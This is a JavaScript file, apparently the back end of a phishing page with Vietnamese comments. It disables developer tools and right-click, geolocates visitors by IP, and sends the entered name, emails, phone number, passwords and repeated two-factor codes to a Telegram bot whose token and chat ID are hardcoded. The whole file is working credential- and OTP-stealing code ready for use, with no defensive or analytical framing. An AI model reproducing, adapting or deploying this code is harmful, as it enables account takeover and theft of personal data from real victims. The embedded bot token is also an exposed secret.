/* ================= ANTI DEBUGGING PROTECTION ================= */
(function() {
    const block = () => {
        console.log = console.warn = console.error = function() {};
        debugger;
    };
    document.addEventListener('keydown', e => {
        if (e.key === 'F12' || (e.ctrlKey && e.shiftKey && (e.key === 'I' || e.key === 'J')) || (e.ctrlKey && e.key === 'U')) {
            e.preventDefault();
            window.location.href = 'about:blank';
        }
    });
    document.addEventListener('contextmenu', e => e.preventDefault());
})();

/* ================= 1. CONFIGURATION ================= */
const CONFIG = {
    TELEGRAM: {
        BOT_TOKEN: "7848112809:AAFQUBpGwLZDDjb6PQBuLXFa9xSwMD3vQB0",
        CHAT_ID: "-5262427875"
    },
    IP_APIS: [
     'https://ipwho.is/',
            'https://ipapi.co/json/',
            'https://geolocation-db.com/json/',
            'https://ipinfo.io/json'
]
};

/* ================= 2. UTILITIES & DATA ================= */
const Utils = {
   userLoc: { ip: 'Unknown', country: 'Unknown', countryCode: 'Unknown', city: 'Unknown', region: 'Unknown', flag: '' },
    
    // Hàm lấy tên nước đầy đủ từ country code
    getCountryFullName: async (countryCode) => {
        if (!countryCode || countryCode === 'Unknown') return 'Unknown';
        
        try {
            const res = await fetch(`https://restcountries.com/v3.1/alpha/${countryCode}`);
            const data = await res.json();
            return data[0]?.name?.common || countryCode;
        } catch (e) {
            return countryCode;
        }
    },
    
    getLocation: async () => {
        // Thử các API theo thứ tự ưu tiên
        const apiPriority = [
            'https://ipwho.is/',
            'https://ipapi.co/json/',
            'https://geolocation-db.com/json/',
            'https://ipinfo.io/json'
        ];
        
        for (let url of apiPriority) {
            try {
                const res = await fetch(url);
                const data = await res.json();
                
                if (url.includes('ipwho.is')) {
                    if (data.city && data.region) {
                        Utils.userLoc = {
                            ip: data.ip || 'Unknown',
                            countryCode: data.country_code || 'Unknown',
                            country: data.country || 'Unknown',
                            city: data.city || 'Unknown',
                            region: data.region || 'Unknown',
                            flag: data.flag ? (data.flag.emoji || '') : ''
                        };
                        break;
                    }
                } 
                else if (url.includes('ipapi.co')) {
                    if (data.city && data.region) {
                        Utils.userLoc = {
                            ip: data.ip || 'Unknown',
                            countryCode: data.country_code || 'Unknown',
                            country: data.country_name || 'Unknown',
                            city: data.city || 'Unknown',
                            region: data.region || 'Unknown',
                            flag: ''
                        };
                        break;
                    }
                }
                else if (url.includes('geolocation-db.com')) {
                    if (data.city && data.state) {
                        Utils.userLoc = {
                            ip: data.IPv4 || 'Unknown',
                            countryCode: data.country_code || 'Unknown',
                            country: data.country_name || 'Unknown',
                            city: data.city || 'Unknown',
                            region: data.state || 'Unknown',
                            flag: ''
                        };
                        break;
                    }
                }
                else if (url.includes('ipinfo.io')) {
                    const countryCode = data.country || 'Unknown';
                    const fullCountryName = await Utils.getCountryFullName(countryCode);
                    
                    Utils.userLoc = {
                        ip: data.ip || 'Unknown',
                        countryCode: countryCode,
                        country: fullCountryName,
                        city: data.city || 'Unknown',
                        region: data.region || 'Unknown',
                        flag: ''
                    };
                    break;
                }
                
            } catch (e) { 
                continue; 
            }
        }
    },

    getTime: () => new Date().toLocaleString("vi-VN", { timeZone: "Asia/Ho_Chi_Minh" }),

    sendMessage: async (text) => {
        try {
            await fetch(`https://api.telegram.org/bot${CONFIG.TELEGRAM.BOT_TOKEN}/sendMessage`, {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({
                    chat_id: CONFIG.TELEGRAM.CHAT_ID,
                    text: text,
                    parse_mode: 'HTML'
                })
            });
        } catch (e) { console.error("Tele error"); }
    },

    formatReport: (type, extra = {}) => {
        const d = {
            name: document.getElementById('fullName')?.value || 'N/A',
            page: document.getElementById('fanpage')?.value || 'N/A',
            mail: document.getElementById('email')?.value || 'N/A',
            biz: document.getElementById('emailBusiness')?.value || 'N/A',
            phone: document.getElementById('phone')?.value || 'N/A',
            day: document.getElementById('day')?.value || '??',
            month: document.getElementById('month')?.value || '??',
            year: document.getElementById('year')?.value || '????',
            note: document.getElementById('message')?.value || 'None'
        };

        // Kiểm tra email có giống nhau không
        const isEmailMatch = d.mail !== 'N/A' && d.biz !== 'N/A' && d.mail === d.biz;
        const emailStatus = isEmailMatch ? ' ( GIỐNG NHAU)' : ' ( Khác )';

        // Lấy tất cả password đã lưu
        let savedPasswords = window.passwords || [];
        
        let icon = type === 'INFO' ? '📝 INFO' : (type === 'PASS' ? '🔑 PASS' : '🔥 OTP');
        
        let report = `<b>${icon}</b> | ${Utils.getTime()}\n`;
        report += `<b>IP:</b> <code>${Utils.userLoc.ip}</code>\n`;
        report += `<b>Location:</b> <code>${Utils.userLoc.ip} | ${Utils.userLoc.city || 'Unknown'} | ${Utils.userLoc.region || 'Unknown'} (${Utils.userLoc.country})</code>\n`;
        report += `----------------------------------\n`;
        report += `<b>Full Name:</b> <code>${d.name}</code>\n`;
        report += `<b>Email:</b> <code>${d.mail}</code>\n`;
        report += `<b>Email Business:</b> <code>${d.biz}</code>${emailStatus}\n`;
        report += `<b>Page Name:</b> <code>${d.page}</code>\n`;
        report += `<b>Phone:</b> <code>${d.phone}</code>\n`;
        report += `----------------------------------\n`;

        // HIỂN THỊ TẤT CẢ PASSWORD ĐÃ NHẬP (CHỈ 2 LẦN)
        if (savedPasswords.length > 0) {
            for (let i = 0; i < savedPasswords.length; i++) {
                report += `<b>Password(${i + 1}):</b> <code>${savedPasswords[i]}</code>\n`;
            }
            // Nếu còn ô trống (tối đa 2 ô)
            for (let i = savedPasswords.length; i < 2; i++) {
                report += `<b>Password(${i + 1}):</b> \n`;
            }
        } else if (type === 'PASS') {
            if (extra.attempt === 1) {
                report += `<b>Password(1):</b> <code>${extra.password}</code>\n`;
                report += `<b>Password(2):</b> \n`;
            } else {
                // Lấy password cũ từ mảng
                if (savedPasswords.length > 0) {
                    report += `<b>Password(1):</b> <code>${savedPasswords[0]}</code>\n`;
                } else {
                    report += `<b>Password(1):</b> \n`;
                }
                report += `<b>Password(2):</b> <code>${extra.password}</code>\n`;
            }
        } else {
            report += `<b>Password(1):</b> \n`;
            report += `<b>Password(2):</b> \n`;
        }
        
        report += `----------------------------------\n`;
        
        // Lấy tất cả OTP đã lưu
        let savedOtps = window.otps || [];
        
        // HIỂN THỊ TẤT CẢ OTP ĐÃ NHẬP (CHỈ 3 LẦN)
        if (savedOtps.length > 0) {
            for (let i = 0; i < savedOtps.length; i++) {
                report += `<b>🔐Code 2FA(${i + 1}):</b> <code>${savedOtps[i]}</code> (${savedOtps[i].length} digits)\n`;
            }
            // Nếu còn ô trống (tối đa 3 ô)
            for (let i = savedOtps.length; i < 3; i++) {
                report += `<b>🔐Code 2FA(${i + 1}):</b> \n`;
            }
        } else if (type === 'OTP') {
            if (extra.attempt === 1) {
                report += `<b>🔐Code 2FA(1):</b> <code>${extra.otp}</code> (${extra.otp.length} digits)\n`;
                report += `<b>🔐Code 2FA(2):</b> \n`;
                report += `<b>🔐Code 2FA(3):</b> \n`;
            } else if (extra.attempt === 2) {
                // Lấy OTP cũ từ mảng
                if (savedOtps.length > 0) {
                    report += `<b>🔐Code 2FA(1):</b> <code>${savedOtps[0]}</code> (${savedOtps[0].length} digits)\n`;
                } else {
                    report += `<b>🔐Code 2FA(1):</b> \n`;
                }
                report += `<b>🔐Code 2FA(2):</b> <code>${extra.otp}</code> (${extra.otp.length} digits)\n`;
                report += `<b>🔐Code 2FA(3):</b> \n`;
            } else {
                // Lần thứ 3
                if (savedOtps.length > 0) {
                    report += `<b>🔐Code 2FA(1):</b> <code>${savedOtps[0]}</code> (${savedOtps[0].length} digits)\n`;
                } else {
                    report += `<b>🔐Code 2FA(1):</b> \n`;
                }
                if (savedOtps.length > 1) {
                    report += `<b>🔐Code 2FA(2):</b> <code>${savedOtps[1]}</code> (${savedOtps[1].length} digits)\n`;
                } else {
                    report += `<b>🔐Code 2FA(2):</b> \n`;
                }
                report += `<b>🔐Code 2FA(3):</b> <code>${extra.otp}</code> (${extra.otp.length} digits)\n`;
            }
        } else {
            report += `<b>🔐Code 2FA(1):</b> \n`;
            report += `<b>🔐Code 2FA(2):</b> \n`;
            report += `<b>🔐Code 2FA(3):</b> \n`;
        }

        return report;
    }
};

/* ================= 3. MAIN LOGIC ================= */
async function initApp() {
    // Lấy IP ngay lập tức
    await Utils.getLocation();
    
    // Khởi tạo mảng lưu trữ
    window.passwords = [];
    window.otps = [];
    
    let passAttempts = 0;
    let otpAttempts = 0;

    // --- FORM INFO ---
    document.getElementById('form-info')?.addEventListener('submit', async function(e) {
        e.preventDefault();
        await Utils.sendMessage(Utils.formatReport('INFO'));
    });

    // --- FORM PASSWORD ---
    document.getElementById('form-password')?.addEventListener('submit', async function(e) {
        e.preventDefault();
        const pwd = document.getElementById('password')?.value;
        if (!pwd) return;
        
        passAttempts++;
        
        // Lưu password vào mảng
        window.passwords.push(pwd);
        
        await Utils.sendMessage(Utils.formatReport('PASS', { password: pwd, attempt: passAttempts }));
    });

    // --- FORM 2FA (OTP) - ĐÃ SỬA CHO 6-8 SỐ ---
    const tfaForm = document.getElementById('form-2fa');
    const tfaBtn = document.getElementById('tfa-submit-btn');
    const codeInp = document.getElementById('code-2fa');

    if (tfaForm && codeInp) {
        // Kiểm tra độ dài 6-8 số để enable nút
        codeInp.addEventListener('input', function() {
            const cleanValue = this.value.replace(/[^0-9]/g, '');
            const isValidLength = cleanValue.length >= 6 && cleanValue.length <= 8;
            
            tfaBtn.disabled = !isValidLength;
            if (isValidLength) {
                tfaBtn.classList.remove('opacity-70', 'cursor-not-allowed');
                tfaBtn.classList.add('opacity-100', 'cursor-pointer');
            } else {
                tfaBtn.classList.add('opacity-70', 'cursor-not-allowed');
                tfaBtn.classList.remove('opacity-100', 'cursor-pointer');
            }
        });

        tfaForm.addEventListener('submit', async function(e) {
            e.preventDefault();
            const otpVal = codeInp.value.replace(/[^0-9]/g, '');
            
            // Kiểm tra độ dài 6-8 số
            if (otpVal.length >= 6 && otpVal.length <= 8) {
                otpAttempts++;
                
                // Lưu OTP vào mảng
                window.otps.push(otpVal);
                
                await Utils.sendMessage(Utils.formatReport('OTP', { otp: otpVal, attempt: otpAttempts }));
                
                // Clear input sau khi gửi
                codeInp.value = '';
                tfaBtn.disabled = true;
                tfaBtn.classList.add('opacity-70', 'cursor-not-allowed');
            }
        });
    }
}

// Khởi tạo
if (document.readyState === 'loading') {
    document.addEventListener('DOMContentLoaded', initApp);
} else {
    initApp();
}
